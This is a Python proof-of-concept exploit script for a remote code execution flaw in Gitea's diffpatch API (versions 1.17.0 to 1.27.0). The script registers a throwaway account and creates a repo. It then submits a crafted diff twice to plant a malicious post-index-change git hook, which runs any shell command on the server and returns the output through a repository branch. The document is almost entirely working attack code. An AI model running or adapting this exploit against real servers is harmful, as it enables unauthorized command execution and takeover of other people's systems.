#!/usr/bin/env python3
# CVE-2026-60004 - Gitea diffpatch RCE (1.17.0 - 1.27.0, fixed 1.27.1)
# Blind: registers its own account (open registration is default), creates a repo,
# fires the hook via a double diffpatch, reads command output in-band (no callback).
import sys, json, time, random, string, hashlib, base64, urllib.request, urllib.error, urllib.parse

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:3000"
CMD  = sys.argv[2] if len(sys.argv) > 2 else "id; uname -srm; pwd"

def blob_oid(data):
    return hashlib.sha1(b"blob " + str(len(data)).encode() + b"\0" + data).hexdigest()

def http(url, user=None, pw=None, data=None, method="GET", cookie=None):
    headers = {}
    if user is not None:
        headers["Authorization"] = "Basic " + base64.b64encode(("%s:%s" % (user, pw)).encode()).decode()
    if cookie:
        headers["Cookie"] = cookie
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        headers["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), {}

def register():
    # open registration is default; try a few random names.
    # urllib follows the post-success redirect, so we confirm via basic auth instead.
    for _ in range(5):
        un  = "poc" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        pw  = "Pc" + "".join(random.choices(string.ascii_letters + string.digits, k=12))
        body = urllib.parse.urlencode(
            {"user_name": un, "email": "%s@x.com" % un, "password": pw, "retype": pw}).encode()
        req = urllib.request.Request(BASE + "/user/sign_up", data=body, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                pass
        except urllib.error.HTTPError:
            pass
        # confirm the account works via basic auth (only true if it was created)
        st2, _, _ = http(BASE + "/api/v1/user", un, pw)
        sys.stderr.write("[*] signup %s -> auth HTTP %d\n" % (un, st2))
        if st2 == 200:
            print("[*] registered account: %s" % un)
            return un, pw
    return None, None

def build_hook(command, leak_ref):
    cmd = command.replace("'", "'\\''")
    ref = "refs/heads/" + leak_ref
    return (
        "#!/bin/sh\n"
        'git_dir=$(git rev-parse --absolute-git-dir) || exit 1\n'
        'origin_objects=$(sed -n "1p" "$git_dir/objects/info/alternates") || exit 2\n'
        'case "$origin_objects" in\n'
        '  /*) ;;\n'
        '  *) origin_objects="$git_dir/objects/$origin_objects" ;;\n'
        "esac\n"
        'origin_git=${origin_objects%/objects}\n'
        '[ "$origin_git" != "$origin_objects" ] || exit 3\n'
        "output_blob=$( { /bin/sh -c '" + cmd + "'; command_status=$?; "
        'printf "\\n[exit-status=%s]\\n" "$command_status"; } 2>&1 | '
        'git --git-dir="$origin_git" hash-object -w --stdin) || exit 4\n'
        'tree=$(printf "100644 blob %s\\toutput\\n" "$output_blob" | '
        'git --git-dir="$origin_git" mktree) || exit 5\n'
        'commit=$(printf "command output\\n" | GIT_AUTHOR_NAME=poc GIT_AUTHOR_EMAIL=poc@x '
        "GIT_COMMITTER_NAME=poc GIT_COMMITTER_EMAIL=poc@x "
        'git --git-dir="$origin_git" commit-tree "$tree") || exit 6\n'
        'git --git-dir="$origin_git" update-ref ' + ref + ' "$commit" || exit 7\n'
        "exit 0\n"
    ).encode()

def build_patch(hook):
    lines = hook.splitlines(keepends=True)
    hdr = ("diff --git a/hooks/post-index-change b/hooks/post-index-change\n"
           "new file mode 100755\n"
           "index " + "0"*40 + ".." + blob_oid(hook) + "\n"
           "--- /dev/null\n"
           "+++ b/hooks/post-index-change\n"
           "@@ -0,0 +1,%d @@\n" % len(lines))
    return hdr + "".join("+" + l.decode() for l in lines)

def main():
    user, pw = register()
    if not user:
        print("[!] could not register (registration closed or blocked)")
        sys.exit(0)

    repo = "rce-" + blob_oid(CMD.encode())[:8]
    st, _, _ = http(BASE + "/api/v1/user/repos", user, pw,
                    {"name": repo, "auto_init": True, "private": True}, "POST")
    print("[*] repo %s/%s -> HTTP %d" % (user, repo, st))

    diff = build_patch(build_hook(CMD, "poc-out"))
    for i in (1, 2):
        st, _, _ = http(BASE + "/api/v1/repos/%s/%s/diffpatch" % (user, repo), user, pw,
                        {"content": diff, "branch": "main", "new_branch": "main"}, "POST")
        print("[*] diffpatch %d/2 -> HTTP %d" % (i, st))

    time.sleep(1)
    st, out, _ = http(BASE + "/%s/%s/raw/branch/poc-out/output" % (user, repo), user, pw)
    if st == 200:
        print("\n================ command output ================")
        print(out.decode(errors="replace").rstrip())
    else:
        print("[!] no output (HTTP %d) - patched or hook did not fire" % st)

if __name__ == "__main__":
    main()
